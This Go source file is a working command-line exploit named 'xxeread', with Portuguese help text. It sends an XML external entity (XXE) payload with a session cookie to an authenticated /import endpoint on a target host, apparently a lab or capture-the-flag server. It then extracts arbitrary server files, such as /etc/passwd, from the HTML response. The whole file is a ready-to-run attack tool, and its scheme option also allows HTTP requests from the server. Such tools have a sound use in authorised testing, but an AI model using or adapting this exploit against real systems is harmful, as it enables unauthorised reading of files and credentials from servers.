package main

import (
	"encoding/json"
	"flag"
	"fmt"
	"html"
	"io"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"
)

var deviceRe = regexp.MustCompile(`(?s)<device>(.*?)</device>`)

var panelOutRe = regexp.MustCompile(`(?s)panel-out.*`)

type event struct {
	Status     string `json:"status,omitempty"`
	HTTPStatus int    `json:"http_status,omitempty"`
	Result     string `json:"result,omitempty"`
	Content    string `json:"content,omitempty"`
	Error      string `json:"error,omitempty"`
}

func main() {
	os.Exit(run())
}

func run() int {
	var (
		cookie  = flag.String("cookie", "", "valor do header Cookie (ex.: \"session=...\") (obrigatorio)")
		path    = flag.String("path", "", "caminho do arquivo a ler via SCHEME:// (obrigatorio)")
		host    = flag.String("host", "admin.orbita.hc", "host do alvo (header Host)")
		rawURL  = flag.String("url", "http://admin.orbita.hc/import", "URL completa do endpoint de import")
		scheme  = flag.String("scheme", "file", "esquema da ENTITY SYSTEM (ex.: file, http)")
		asJSON  = flag.Bool("json", false, "saida em NDJSON (um objeto JSON por linha)")
		timeout = flag.Duration("timeout", 15*time.Second, "timeout da requisicao HTTP")
	)

	flag.Usage = func() {
		fmt.Fprintf(os.Stderr, `xxeread - le um arquivo do host alvo via XXE no endpoint autenticado /import

Uso AUTORIZADO apenas. Monta o payload XXE:
  <?xml version="1.0"?><!DOCTYPE m [<!ENTITY x SYSTEM "SCHEME://PATH">]><manifest><device>&x;</device></manifest>
e o envia via POST (application/x-www-form-urlencoded) como manifest=<xml>, com o Cookie fornecido.
A resposta HTML tem o conteudo extraido entre <device>...</device> no bloco panel-out, com unescape de entidades.

Flags:
`)
		flag.PrintDefaults()
		fmt.Fprintf(os.Stderr, `
Exemplo:
  xxeread -cookie "session=abc123" -path /etc/passwd
  xxeread -cookie "session=abc123" -path /etc/hostname -json

Formato -json (NDJSON):
  {"status":"request","http_status":200}
  {"result":"ok","content":"...conteudo cru..."}
  ou {"result":"err","error":"invalid XML / rejected"}
  ou {"result":"empty"}

Respeita HTTP_PROXY/HTTPS_PROXY via http.ProxyFromEnvironment.
`)
	}

	flag.Parse()

	if *cookie == "" || *path == "" {
		fmt.Fprintln(os.Stderr, "erro: -cookie e -path sao obrigatorios")
		flag.Usage()
		return 2
	}

	systemID := *scheme + "://" + *path
	xml := `<?xml version="1.0"?><!DOCTYPE m [<!ENTITY x SYSTEM "` + systemID + `">]><manifest><device>&x;</device></manifest>`

	form := url.Values{}
	form.Set("manifest", xml)

	req, err := http.NewRequest(http.MethodPost, *rawURL, strings.NewReader(form.Encode()))
	if err != nil {
		return fail(*asJSON, fmt.Sprintf("montando requisicao: %v", err))
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Cookie", *cookie)
	if *host != "" {
		req.Host = *host
		req.Header.Set("Host", *host)
	}

	client := &http.Client{
		Timeout: *timeout,
		Transport: &http.Transport{
			Proxy: http.ProxyFromEnvironment,
		},
	}

	resp, err := client.Do(req)
	if err != nil {
		return fail(*asJSON, fmt.Sprintf("requisicao falhou: %v", err))
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return fail(*asJSON, fmt.Sprintf("lendo resposta: %v", err))
	}

	fmt.Fprintf(os.Stderr, "HTTP %s\n", resp.Status)

	htmlStr := string(body)

	if strings.Contains(htmlStr, "panel-err") {
		if *asJSON {
			emit(event{HTTPStatus: resp.StatusCode, Result: "err", Error: "invalid XML / rejected"})
		} else {
			fmt.Println("ERR: invalid XML / rejected")
		}
		return 0
	}

	search := htmlStr
	if m := panelOutRe.FindString(htmlStr); m != "" {
		search = m
	}

	m := deviceRe.FindStringSubmatch(search)
	if m == nil {
		m = deviceRe.FindStringSubmatch(htmlStr)
	}

	if m == nil {
		if *asJSON {
			emit(event{HTTPStatus: resp.StatusCode, Result: "empty"})
		} else {
			fmt.Println("EMPTY (arquivo ausente ou vazio)")
		}
		return 0
	}

	content := html.UnescapeString(m[1])

	if strings.TrimSpace(content) == "" {
		if *asJSON {
			emit(event{HTTPStatus: resp.StatusCode, Result: "empty"})
		} else {
			fmt.Println("EMPTY (arquivo ausente ou vazio)")
		}
		return 0
	}

	if *asJSON {
		emit(event{HTTPStatus: resp.StatusCode, Result: "ok", Content: content})
	} else {
		fmt.Print(content)
	}
	return 0
}

func emit(e event) {
	b, _ := json.Marshal(e)
	fmt.Println(string(b))
}

func fail(asJSON bool, msg string) int {
	if asJSON {
		emit(event{Result: "error", Error: msg})
	} else {
		fmt.Fprintln(os.Stderr, "erro:", msg)
	}
	return 1
}
